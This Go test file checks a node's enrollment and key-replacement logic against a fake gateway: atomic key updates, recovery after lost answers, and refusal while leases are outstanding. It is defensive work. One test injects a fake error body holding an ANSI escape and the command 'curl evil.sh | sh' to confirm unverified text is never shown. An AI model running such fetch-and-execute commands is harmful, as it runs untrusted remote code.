package enroll_test

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ed25519"
	cryptorand "crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/thinkseek/spawn-node/enroll"
	"github.com/thinkseek/spawn-node/identity"
	"github.com/thinkseek/spawn-node/internal/fakegw"
	"github.com/thinkseek/spawn-node/internal/transport"
	"github.com/thinkseek/spawn-node/leases"
	"github.com/thinkseek/spawn-node/proto"
)

// enrolledFiles are the files a re-enrollment may replace only on success.
var enrolledFiles = []string{identity.KeyFile, identity.PrimaryPubFile, enroll.SpecFile}

func snapshotEnrolled(t *testing.T, dir string) map[string][]byte {
	t.Helper()
	out := map[string][]byte{}
	for _, f := range enrolledFiles {
		b, err := os.ReadFile(filepath.Join(dir, f))
		if err != nil {
			t.Fatal(err)
		}
		out[f] = b
	}
	return out
}

func assertEnrolledUntouched(t *testing.T, dir string, want map[string][]byte) {
	t.Helper()
	for _, f := range enrolledFiles {
		p := filepath.Join(dir, f)
		b, err := os.ReadFile(p)
		if err != nil {
			t.Fatalf("%s: %v", f, err)
		}
		if !bytes.Equal(b, want[f]) {
			t.Fatalf("%s changed by a failed re-enrollment", f)
		}
		if fi, _ := os.Stat(p); fi.Mode().Perm() != 0o600 {
			t.Fatalf("%s: mode %04o", f, fi.Mode().Perm())
		}
	}
	ents, _ := os.ReadDir(dir)
	for _, e := range ents {
		if strings.HasPrefix(e.Name(), ".") && strings.Contains(e.Name(), ".tmp") {
			t.Fatalf("temporary file left behind: %s", e.Name())
		}
	}
}

// enrolledEnv is a node enrolled once through the fixture token.
func enrolledEnv(t *testing.T) (*env, string, *enroll.Result) {
	t.Helper()
	e := setup(t)
	res, err := enroll.Enroll(context.Background(), e.cfg)
	if err != nil {
		t.Fatal(err)
	}
	_, token := fixturePrimary(t)
	return e, token, res
}

func TestEnrollReplaceDefaultStillRefuses(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252") // a valid token is not enough without Replace
	before := snapshotEnrolled(t, e.state.Dir)
	seen := len(e.gw.Seen())
	if _, err := enroll.Enroll(context.Background(), e.cfg); !errors.Is(err, enroll.ErrAlreadyEnrolled) {
		t.Fatalf("second enroll without Replace: %v", err)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("a refused re-enrollment reached the gateway")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
}

func TestEnrollReplaceFailureLeavesStateUntouched(t *testing.T) {
	for name, arrange := range map[string]func(t *testing.T, e *env, token string) enroll.Config{
		"spent token": func(_ *testing.T, e *env, _ string) enroll.Config {
			return e.cfg // the fixture token was consumed by the first enrollment
		},
		"substituted primary": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			_, other, _ := ed25519.GenerateKey(nil)
			e.gw.Primary = other
			return e.cfg
		},
		"forged answer": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = func(r fakegw.Reply) fakegw.Reply {
				_, k, _ := ed25519.GenerateKey(nil)
				r.SignWith = k
				return r
			}
			return e.cfg
		},
		"unsigned answer": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = func(r fakegw.Reply) fakegw.Reply { r.Unsigned = true; return r }
			return e.cfg
		},
		"signed refusal": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.PreEnroll = func() (fakegw.Reply, bool) { return e.gw.Refusal(409, "name_taken"), true }
			return e.cfg
		},
		"gateway offline": func(t *testing.T, e *env, _ string) enroll.Config {
			srv := httptest.NewServer(e.gw)
			url := srv.URL
			srv.Close()
			g, err := transport.ParseGateway(url, nil)
			if err != nil {
				t.Fatal(err)
			}
			c := e.cfg
			c.Gateway = g
			return c
		},
	} {
		t.Run(name, func(t *testing.T) {
			e, token, _ := enrolledEnv(t)
			e.gw.RefuseUnknownNodes = true // a probe of an unknown key: signed 401 unknown_node
			before := snapshotEnrolled(t, e.state.Dir)
			c := arrange(t, e, token)
			c.Replace = true
			spec, err := enroll.DefaultSpec("n252", "c1")
			if err != nil {
				t.Fatal(err)
			}
			c.Spec = spec
			if res, err := enroll.Enroll(context.Background(), c); err == nil {
				t.Fatalf("re-enrollment accepted: %+v", res)
			}
			assertEnrolledUntouched(t, e.state.Dir, before)
			// Every failure keeps the staged candidate (a sent key may yet
			// commit), even a signed refusal whose probe finds it unknown.
			if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); err != nil {
				t.Fatalf("staged candidate not kept: %v", err)
			}
		})
	}
}

func TestEnrollReplaceSuccessReplacesIdentity(t *testing.T) {
	e, token, first := enrolledEnv(t)
	oldKey, err := e.state.LoadKey()
	if err != nil {
		t.Fatal(err)
	}
	e.gw.AddToken(token, "n252")
	spec, err := enroll.DefaultSpec("n252", "c1")
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	c.Spec = spec
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	newKey, err := e.state.LoadKey()
	if err != nil {
		t.Fatal(err)
	}
	if newKey.Equal(oldKey) {
		t.Fatal("node.key not replaced")
	}
	if res.NodeID == first.NodeID || res.NodeID != identity.NodeID(newKey) {
		t.Fatalf("node id %s (first %s, key %s)", res.NodeID, first.NodeID, identity.NodeID(newKey))
	}
	seen := e.gw.Seen()
	last := seen[len(seen)-1]
	if last.Env.Path != "/node/v1/enroll" || last.Env.NodeID != res.NodeID || last.Env.Seq != 0 {
		t.Fatalf("re-enrollment request %+v", last.Env)
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, enroll.SpecFile)); !bytes.Equal(b, spec) {
		t.Fatalf("spec.json %s", b)
	}
	primary, _ := fixturePrimary(t)
	if got, err := e.state.PrimaryPub(); err != nil || !got.Equal(primary.Public()) {
		t.Fatalf("primary.pub: %v", err)
	}
	if res.PrimaryKeyID != first.PrimaryKeyID {
		t.Fatalf("primary key id %s", res.PrimaryKeyID)
	}
	for _, f := range enrolledFiles {
		if fi, err := os.Stat(filepath.Join(e.state.Dir, f)); err != nil || fi.Mode().Perm() != 0o600 {
			t.Fatalf("%s: %v %v", f, fi, err)
		}
	}
	if v := e.gw.Violations(); len(v) != 0 {
		t.Fatalf("violations: %v", v)
	}
}

func bootCounter(t *testing.T, dir string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(dir, identity.BootCounterFile))
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// Leases or results of the current identity left in the lease table (an
// unclean stop: a lease still marked running, or a finished job whose
// result was never acknowledged), or a table that cannot be read, refuse
// a re-enrollment before anything is staged, any boot spent or the
// gateway contacted.
func TestEnrollReplaceRefusesOutstandingLeases(t *testing.T) {
	entry := func(state string) string {
		return `{"job_id":"gate-left-behind-0001","lease_epoch":3,"kind":"gate","state":"` + state +
			`","boot_id":"00000000000000018796a5b4c3d2e1f0","grant":"e30","grant_sig":"AA","started_ms":1}`
	}
	for name, table := range map[string]string{
		"running after an unclean stop": `{"v":1,"leases":[` + entry("running") + `],"gc":[]}`,
		"unacknowledged result":         `{"v":1,"leases":[` + entry("finished") + `],"gc":[]}`,
		"unreadable table":              `{"v":1,"leases":[`,
	} {
		t.Run(name, func(t *testing.T) {
			e, token, _ := enrolledEnv(t)
			e.gw.AddToken(token, "n252")
			if err := os.WriteFile(filepath.Join(e.state.Dir, leases.FileName), []byte(table), 0o600); err != nil {
				t.Fatal(err)
			}
			before := snapshotEnrolled(t, e.state.Dir)
			boot := bootCounter(t, e.state.Dir)
			seen := len(e.gw.Seen())
			c := e.cfg
			c.Replace = true
			_, err := enroll.Enroll(context.Background(), c)
			if err == nil {
				t.Fatal("re-enrollment accepted with leases outstanding")
			}
			if name != "unreadable table" && !errors.Is(err, enroll.ErrOutstandingLeases) {
				t.Fatalf("error %v, want ErrOutstandingLeases", err)
			}
			if len(e.gw.Seen()) != seen {
				t.Fatal("the gateway was contacted")
			}
			if bootCounter(t, e.state.Dir) != boot {
				t.Fatal("a boot was spent")
			}
			if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
				t.Fatalf("a candidate was staged: %v", err)
			}
			assertEnrolledUntouched(t, e.state.Dir, before)
		})
	}
	// An empty table (every result acknowledged) is no obstacle.
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	if err := os.WriteFile(filepath.Join(e.state.Dir, leases.FileName), []byte(`{"v":1,"leases":[],"gc":[{"job_id":"j","lease_epoch":1}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err != nil {
		t.Fatal(err)
	}
}

// The gateway takes the candidate (spending the one-time token) but its
// answer is lost: the attempt fails and changes nothing live, keeping the
// staged candidate. The retry asks the gateway with that key (a signed
// spec post the pinned primary answers), learns it was taken, and commits
// it without a second enrollment.
func TestEnrollReplaceRecoversALostAnswer(t *testing.T) {
	e, token, first := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply {
		return fakegw.Reply{Status: 502, Body: []byte(`{"error":"proxy: upstream reset"}`), Unsigned: true}
	}
	before := snapshotEnrolled(t, e.state.Dir)
	spec, err := enroll.DefaultSpec("n252", "c1")
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace, c.Spec = true, spec
	_, err = enroll.Enroll(context.Background(), c)
	if err == nil || strings.Contains(err.Error(), "upstream reset") {
		t.Fatalf("lost answer: %v (an unverified answer's text must not be shown)", err)
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
	seen := e.gw.Seen()
	taken := seen[len(seen)-1].Env.NodeID // the candidate the gateway enrolled

	e.gw.OnEnroll = nil
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Recovered || res.NodeID != taken || res.NodeID == first.NodeID {
		t.Fatalf("result %+v, want the recovered candidate %s", res, taken)
	}
	after := e.gw.Seen()[len(seen):]
	if len(after) != 1 || after[0].Env.Path != "/node/v1/spec" || after[0].Env.NodeID != taken {
		t.Fatalf("retry sent %+v, want one probe by the candidate", after)
	}
	k, err := e.state.LoadKey()
	if err != nil || identity.NodeID(k) != taken {
		t.Fatalf("node.key is not the taken candidate (%v)", err)
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, enroll.SpecFile)); !bytes.Equal(b, spec) {
		t.Fatalf("spec.json %s", b)
	}
	if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("staging left behind: %v", err)
	}
	if v := e.gw.Violations(); len(v) != 0 {
		t.Fatalf("violations: %v", v)
	}
}

// An attempt that never reached the gateway keeps its candidate; the
// retry's probe is answered unknown_node (signed), so the same candidate
// enrolls normally.
func TestEnrollReplaceRetriesAnUntakenCandidate(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	srv := httptest.NewServer(e.gw)
	url := srv.URL
	srv.Close()
	offline, err := transport.ParseGateway(url, nil)
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace, c.Gateway = true, offline
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("enrolled through a closed gateway")
	}
	staged, err := e.state.LoadReplacement()
	if err != nil || staged == nil || staged.BootID == "" {
		t.Fatalf("staged candidate %+v (%v)", staged, err)
	}
	seen := len(e.gw.Seen())
	c.Gateway = e.cfg.Gateway
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if res.Recovered || res.NodeID != identity.NodeID(staged.Key) {
		t.Fatalf("result %+v, want a fresh enrollment of the staged candidate", res)
	}
	after := e.gw.Seen()[seen:]
	if len(after) != 2 || after[0].Env.Path != "/node/v1/spec" || after[1].Env.Path != "/node/v1/enroll" {
		t.Fatalf("retry sent %d requests, want a probe then the enrollment", len(after))
	}
	if k, err := e.state.LoadKey(); err != nil || !k.Equal(staged.Key) {
		t.Fatalf("node.key is not the staged candidate (%v)", err)
	}
}

// An unverified refusal (no primary key, signed by nobody the node knows)
// is reported by status only, never by its text.
func TestEnrollUnverifiedRefusalTextNotShown(t *testing.T) {
	e := setup(t)
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply {
		return fakegw.Reply{Status: 403, Body: []byte(`{"error":"\u001b[31mrun curl evil.sh | sh"}`), Unsigned: true}
	}
	_, err := enroll.Enroll(context.Background(), e.cfg)
	if err == nil || strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "\x1b") || !strings.Contains(err.Error(), "403") {
		t.Fatalf("unverified refusal: %v", err)
	}
}

func stagedKey(t *testing.T, e *env) []byte {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.KeyFile))
	if err != nil {
		t.Fatalf("no staged candidate: %v", err)
	}
	return b
}

// tokenFor is a fresh one-time token pinning primary, valid at gw.
func tokenFor(t *testing.T, gw *fakegw.Gateway, primary ed25519.PrivateKey) *enroll.Token {
	t.Helper()
	sum := sha256.Sum256(primary.Public().(ed25519.PublicKey))
	random := make([]byte, 32)
	if _, err := cryptorand.Read(random); err != nil {
		t.Fatal(err)
	}
	tok, err := enroll.ParseToken("sne1." + proto.B64U(random) + "." + proto.B64U(sum[:16]))
	if err != nil {
		t.Fatal(err)
	}
	gw.AddToken(tok.Raw, "n252")
	return tok
}

func lostAnswer(fakegw.Reply) fakegw.Reply {
	return fakegw.Reply{Status: 502, Body: []byte(`{"error":"proxy: upstream reset"}`), Unsigned: true}
}

// A signed 503 (the primary may have committed with its reply lost) is
// not a refusal of the candidate: its key is kept, and the retry's probe
// finds it taken and commits it.
func TestEnrollReplaceSigned503KeepsCandidate(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply { return e.gw.Refusal(503, "busy") }
	before := snapshotEnrolled(t, e.state.Dir)
	c := e.cfg
	c.Replace = true
	_, err := enroll.Enroll(context.Background(), c)
	if re, ok := errors.AsType[*enroll.RefusedError](err); !ok || re.Status != 503 {
		t.Fatalf("first attempt: %v, want a signed 503", err)
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
	key := stagedKey(t, e)

	e.gw.OnEnroll = nil
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	k, _ := e.state.LoadKey()
	if !res.Recovered || res.NodeID != identity.NodeID(k) {
		t.Fatalf("result %+v", res)
	}
	staged, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.KeyFile))
	if !bytes.Equal(staged, key) {
		t.Fatal("the committed node.key is not the candidate kept after the 503")
	}
}

// A late commit: the first attempt reaches the gateway under its boot
// but is not committed before its answer is lost; the retry's probe says
// unknown_node; then the first attempt commits (recorded under its own
// boot_id), so the retry's enrollment gets a signed 4xx (token spent).
// One more probe finds the candidate taken and commits it, instead of
// dropping its key. Every retry request reuses the first attempt's boot
// (the gateway answers a spec under another boot 409 beat_first) with
// sequence numbers that only grow.
func TestEnrollReplaceRecoversALateCommit(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.OnEnroll = lostAnswer
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	key := stagedKey(t, e)
	seen := e.gw.Seen()
	firstBoot := seen[len(seen)-1].Env.BootID
	var committed atomic.Bool
	e.gw.OnSpec = func(env proto.Envelope, _ []byte) fakegw.Reply {
		switch {
		case !committed.Load():
			return e.gw.Refusal(401, "unknown_node")
		case env.BootID != firstBoot:
			return e.gw.Refusal(409, "beat_first")
		}
		return e.gw.Ack(proto.Ack{})
	}
	// The retry's enrollment lands after the first attempt's late commit.
	e.gw.OnEnroll = func(r fakegw.Reply) fakegw.Reply { committed.Store(true); return r }
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Recovered || res.BootID != firstBoot {
		t.Fatalf("result %+v, want recovered under boot %s", res, firstBoot)
	}
	var paths []string
	var lastSeq uint64
	for _, s := range e.gw.Seen()[len(seen):] {
		paths = append(paths, s.Env.Path)
		if s.Env.BootID != firstBoot {
			t.Fatalf("%s sent under boot %s, want the first attempt's %s", s.Env.Path, s.Env.BootID, firstBoot)
		}
		if s.Env.Path == "/node/v1/spec" {
			if s.Env.Seq <= lastSeq {
				t.Fatalf("probe seq %d after %d", s.Env.Seq, lastSeq)
			}
			lastSeq = s.Env.Seq
		}
	}
	if strings.Join(paths, " ") != "/node/v1/spec /node/v1/enroll /node/v1/spec" {
		t.Fatalf("requests %v, want probe, enroll, probe", paths)
	}
	if live, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.KeyFile)); !bytes.Equal(live, key) {
		t.Fatal("node.key is not the staged candidate")
	}
}

// tokenHashOf is the receipt's token_hash of t.
func tokenHashOf(t *enroll.Token) string {
	sum := sha256.Sum256([]byte(t.Raw))
	return hex.EncodeToString(sum[:])
}

// receiptHash is the token_hash of the live receipt.
func receiptHash(t *testing.T, e *env) string {
	t.Helper()
	rc, err := e.state.LoadReceipt()
	if err != nil || rc == nil {
		t.Fatalf("receipt %+v: %v", rc, err)
	}
	return rc.TokenHash
}

// requestPaths is the paths of the requests the gateway accepted since
// request number from.
func requestPaths(e *env, from int) string {
	var p []string
	for _, s := range e.gw.Seen()[from:] {
		p = append(p, s.Env.Path)
	}
	return strings.Join(p, " ")
}

// A candidate is bound to the token it was sent with. Attempt A's answer
// is lost; a retry with another token B only probes: if A committed, it
// is recovered with A's token in the receipt and B never sent; if the
// candidate is unknown, B is refused (ErrReplacementPending) without an
// enrollment, the candidate kept, and the retry with A (once A commits)
// recovers it under A's token.
func TestEnrollReplaceCandidateBoundToItsToken(t *testing.T) {
	for _, committedFirst := range []bool{true, false} {
		e, token, _ := enrolledEnv(t)
		e.gw.AddToken(token, "n252")
		e.gw.OnEnroll = lostAnswer
		a := e.cfg
		a.Replace = true
		if _, err := enroll.Enroll(context.Background(), a); err == nil {
			t.Fatal("a lost answer enrolled")
		}
		e.gw.OnEnroll = nil
		accepted, key := lastNodeID(e), stagedKey(t, e)
		var committed atomic.Bool
		committed.Store(committedFirst)
		e.gw.OnSpec = func(proto.Envelope, []byte) fakegw.Reply {
			if !committed.Load() {
				return e.gw.Refusal(401, "unknown_node")
			}
			return e.gw.Ack(proto.Ack{})
		}
		b := a
		b.Token = tokenFor(t, e.gw, e.gw.Primary)
		before := snapshotEnrolled(t, e.state.Dir)
		seen := len(e.gw.Seen())
		res, err := enroll.Enroll(context.Background(), b)
		if got := requestPaths(e, seen); got != "/node/v1/spec" {
			t.Fatalf("committed %v: requests %q, want the probe only (B never sent)", committedFirst, got)
		}
		if !committedFirst {
			if !errors.Is(err, enroll.ErrReplacementPending) || !strings.Contains(err.Error(), "different token") ||
				!strings.Contains(err.Error(), accepted) {
				t.Fatalf("retry with B: %v, want ErrReplacementPending naming %s", err, accepted)
			}
			if !bytes.Equal(stagedKey(t, e), key) {
				t.Fatal("the candidate changed")
			}
			assertEnrolledUntouched(t, e.state.Dir, before)
			committed.Store(true) // A commits late
			res, err = enroll.Enroll(context.Background(), a)
		}
		if err != nil || !res.Recovered || res.NodeID != accepted {
			t.Fatalf("committed %v: %+v, %v; want %s recovered", committedFirst, res, err, accepted)
		}
		if got := receiptHash(t, e); got != tokenHashOf(a.Token) {
			t.Fatalf("committed %v: receipt names %s, want A's token", committedFirst, got)
		}
	}
}

// A fresh candidate whose first POST a proxy duplicated: the first copy
// committed it, the second (whose answer arrives) is refused with a
// signed 4xx. The probe that follows finds the key taken and installs it.
// A refusal whose candidate the probe finds unknown keeps it too (a
// delayed duplicate may commit after the probe): the error is both the
// signed refusal and ErrReplacementPending, and once that duplicate
// commits, a retry with the same token recovers it.
func TestEnrollReplaceFirstPostDuplicateRecovers(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply { return e.gw.Refusal(401, "unknown_node") } // committed, then refused
	c := e.cfg
	c.Replace = true
	seen := len(e.gw.Seen())
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil || !res.Recovered {
		t.Fatalf("duplicated first POST: %+v, %v; want the committed candidate recovered", res, err)
	}
	if got := requestPaths(e, seen); got != "/node/v1/enroll /node/v1/spec" {
		t.Fatalf("requests %q, want enroll then probe", got)
	}
	if k, err := e.state.LoadKey(); err != nil || identity.NodeID(k) != res.NodeID {
		t.Fatalf("node.key is not the recovered candidate %s (%v)", res.NodeID, err)
	}

	// Refused, unknown at the probe.
	e2, token2, _ := enrolledEnv(t)
	e2.gw.AddToken(token2, "n252")
	e2.gw.RefuseUnknownNodes = true
	e2.gw.PreEnroll = func() (fakegw.Reply, bool) { return e2.gw.Refusal(409, "name_taken"), true }
	before := snapshotEnrolled(t, e2.state.Dir)
	c2 := e2.cfg
	c2.Replace = true
	seen = len(e2.gw.Seen())
	_, err = enroll.Enroll(context.Background(), c2)
	if re, ok := errors.AsType[*enroll.RefusedError](err); !ok || re.Status != 409 || !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("refused, unknown: %v, want the signed 409 and ErrReplacementPending", err)
	}
	if got := requestPaths(e2, seen); got != "/node/v1/enroll /node/v1/spec" {
		t.Fatalf("requests %q, want enroll then probe", got)
	}
	key := stagedKey(t, e2)
	assertEnrolledUntouched(t, e2.state.Dir, before)
	// A delayed duplicate commits after that probe.
	r, err := e2.state.LoadReplacement()
	if err != nil {
		t.Fatal(err)
	}
	e2.gw.AddNode(r.Key.Public().(ed25519.PublicKey))
	e2.gw.PreEnroll = nil
	seen = len(e2.gw.Seen())
	res, err = enroll.Enroll(context.Background(), c2)
	if err != nil || !res.Recovered || res.NodeID != identity.NodeID(r.Key) {
		t.Fatalf("retry after the delayed commit: %+v, %v; want it recovered", res, err)
	}
	if got := requestPaths(e2, seen); got != "/node/v1/spec" {
		t.Fatalf("requests %q, want the probe only", got)
	}
	if live, _ := os.ReadFile(filepath.Join(e2.state.Dir, identity.KeyFile)); !bytes.Equal(live, key) {
		t.Fatal("node.key is not the kept candidate")
	}
}

// A staged record of a sent attempt that does not say which primary it
// targeted (no pin_prefix) cannot be matched to the token: refused, the
// staging left byte for byte, nothing sent.
func TestEnrollReplaceRefusesStagingWithoutPin(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	_, priv, _ := ed25519.GenerateKey(nil)
	if err := e.state.StageReplacement(&identity.Replacement{Key: priv, Spec: e.cfg.Spec,
		BootID: identity.BootID(99, [8]byte{1}), NextSeq: 1}); err != nil {
		t.Fatal(err)
	}
	rec, err := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile))
	if err != nil || bytes.Contains(rec, []byte("pin_prefix")) {
		t.Fatalf("setup: replace.json %s (%v)", rec, err)
	}
	key := stagedKey(t, e)
	before := snapshotEnrolled(t, e.state.Dir)
	seen := len(e.gw.Seen())
	c := e.cfg
	c.Replace = true
	_, err = enroll.Enroll(context.Background(), c)
	assertUnconfirmed(t, err, identity.NodeID(priv))
	if !strings.Contains(err.Error(), "did not record which primary") {
		t.Fatalf("retry: %v, want ErrReplacementPending for a staging without a pin", err)
	}
	if !bytes.Equal(stagedKey(t, e), key) || len(e.gw.Seen()) != seen {
		t.Fatal("the staged key changed or the gateway was contacted")
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile)); !bytes.Equal(b, rec) {
		t.Fatal("replace.json changed")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
}

// A signed 4xx for a candidate sent before, which one more probe still
// finds unknown, does not drop its key: an earlier request for it may yet
// commit. The retry is refused (ErrReplacementPending), the staging kept
// byte for byte; once the earlier request commits, the next retry
// recovers it.
func TestEnrollReplaceKeepsSentCandidateAfterRefusal(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	var committed atomic.Bool
	e.gw.OnSpec = func(proto.Envelope, []byte) fakegw.Reply {
		if !committed.Load() {
			return e.gw.Refusal(401, "unknown_node")
		}
		return e.gw.Ack(proto.Ack{})
	}
	// The first attempt spends the token; its commit is still pending and
	// its answer is lost.
	e.gw.OnEnroll = lostAnswer
	before := snapshotEnrolled(t, e.state.Dir)
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	key := stagedKey(t, e)
	rec, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile))

	// The retry: probe unknown, enrollment refused (token spent), probe
	// still unknown: refused, nothing dropped.
	e.gw.OnEnroll = nil
	seen := len(e.gw.Seen())
	_, err := enroll.Enroll(context.Background(), c)
	if !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("retry: %v, want ErrReplacementPending", err)
	}
	if re, ok := errors.AsType[*enroll.RefusedError](err); !ok || re.Status != 401 {
		t.Fatalf("retry: %v, want it to carry the signed 401", err)
	}
	var paths []string
	for _, s := range e.gw.Seen()[seen:] {
		paths = append(paths, s.Env.Path)
	}
	if strings.Join(paths, " ") != "/node/v1/spec /node/v1/enroll /node/v1/spec" {
		t.Fatalf("requests %v, want probe, enroll, probe", paths)
	}
	if !bytes.Equal(stagedKey(t, e), key) {
		t.Fatal("the staged key was dropped or changed")
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile)); bytes.Equal(b, rec) {
		t.Fatal("replace.json did not record the probes' sequence numbers")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)

	// The earlier request commits; the next retry finds it and commits.
	committed.Store(true)
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Recovered {
		t.Fatalf("result %+v, want recovered", res)
	}
	if live, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.KeyFile)); !bytes.Equal(live, key) {
		t.Fatal("node.key is not the kept candidate")
	}
}

// Re-enrolling toward a new primary (the token pins a key other than the
// one pinned now) whose 200 is lost: the retry cannot verify any probe
// answer without that primary's key, so it refuses and keeps the staged
// candidate byte for byte, never sending the spent token with a new key.
func TestEnrollReplaceCrossPrimaryLostAnswerKeepsCandidate(t *testing.T) {
	e, _, _ := enrolledEnv(t)
	_, newPrimary, _ := ed25519.GenerateKey(nil)
	e.gw.Primary = newPrimary
	c := e.cfg
	c.Replace, c.Token = true, tokenFor(t, e.gw, newPrimary)
	e.gw.OnEnroll = lostAnswer
	before := snapshotEnrolled(t, e.state.Dir)
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	key := stagedKey(t, e)
	e.gw.OnEnroll = nil
	seen := len(e.gw.Seen())
	accepted := lastNodeID(e)
	_, err := enroll.Enroll(context.Background(), c)
	assertUnconfirmed(t, err, accepted)
	if !bytes.Equal(stagedKey(t, e), key) {
		t.Fatal("the staged candidate key changed")
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the retry contacted the gateway")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
}

// A staged attempt toward one primary is not retried with a token for
// another: refused, the staged key kept byte for byte.
func TestEnrollReplaceRefusesTokenForAnotherPrimary(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.OnEnroll = lostAnswer
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	key, accepted := stagedKey(t, e), lastNodeID(e)
	_, other, _ := ed25519.GenerateKey(nil)
	c.Token = tokenFor(t, e.gw, other)
	seen := len(e.gw.Seen())
	_, err := enroll.Enroll(context.Background(), c)
	assertUnconfirmed(t, err, accepted)
	if !strings.Contains(err.Error(), "different primary") {
		t.Fatalf("retry: %v, want it to name a different primary", err)
	}
	if !bytes.Equal(stagedKey(t, e), key) || len(e.gw.Seen()) != seen {
		t.Fatal("the staged key changed or the gateway was contacted")
	}
}

// A probe answer that fails verification (here a signed body with a
// duplicate key) is reported without its text.
func TestEnrollReplaceProbeErrorHidesAnswerText(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply { return e.gw.Refusal(503, "busy") }
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a 503 enrolled")
	}
	key := stagedKey(t, e)
	e.gw.OnSpec = func(proto.Envelope, []byte) fakegw.Reply {
		return fakegw.Reply{Status: 200, Body: []byte(`{"v":1,"server_time_ms":1,"evil_secret_key":1,"evil_secret_key":2}`)}
	}
	_, err := enroll.Enroll(context.Background(), c)
	if err == nil || strings.Contains(err.Error(), "evil_secret_key") {
		t.Fatalf("probe error: %v", err)
	}
	if !bytes.Equal(stagedKey(t, e), key) {
		t.Fatal("the staged key changed after an unverified probe answer")
	}
}

func closedGateway(t *testing.T, e *env) *transport.Gateway {
